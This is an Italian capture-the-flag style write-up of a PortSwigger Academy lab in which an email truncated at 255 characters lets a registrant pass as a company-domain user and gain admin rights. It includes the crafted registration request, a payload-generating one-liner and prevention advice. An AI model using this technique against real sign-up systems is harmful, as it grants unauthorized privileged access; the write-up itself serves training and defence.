# Lab 06 — Gestione incoerente di input eccezionali

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/business-logic/06-inconsistent-handling-of-exceptional-input.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | — |
| **Note sessione** | Troncamento email a 255 char (238 + 17) — micro-indizio |
| **Strumento** | Burp Suite Community (Repeater, Email client) |
| **Classe** | Input Truncation / Logic Flaw (CWE-20, CWE-840) |

## Sintesi

Alla registrazione la mail di conferma arrivava all'indirizzo completo, ma
il sito salvava solo i primi 255 caratteri. Ho usato un prefisso da `255 -
17 = 238` caratteri seguito da `@dontwannacry.com.<tuo-sottodominio>`: la
conferma è arrivata a me, ma l'email salvata finiva con `@dontwannacry.com`
e mi ha dato i permessi admin.

## Meccanismo e Attacco

- **Osservazione:** con una email molto lunga prima della `@` non dava errore, ma nel profilo
  si vedeva tagliata a **255 caratteri**.
- **Setup:** ho contato `@dontwannacry.com` (17 char), ho fatto il prefisso da `238`
  char (`255 - 17`) e ho aggiunto il mio sottodominio di posta per ricevere
  il link di conferma.

```http
POST /register HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=test&email=<238x 'a'>%40dontwannacry.com.<sottodominio>&password=test

# Generatore payload (da incollare in Repeater):
# python3 -c 'print("a"*238 + "@dontwannacry.com.<sottodominio>")'
# Risultato salvato (255 char): <238x 'a'>@dontwannacry.com
```

## Prevenzione e Note VDP

- Non fermarsi al `200`/`302` della `POST`: guardare sempre il valore
  **salvato** (`GET` profilo/API) e provare in Repeater i limiti di
  lunghezza (`> 100 / 255 / 320`).
- **Fix:** rifiutare gli input troppo lunghi invece di tagliarli, e dare i
  permessi con dei ruoli lato server, mai guardando come finisce l'email.
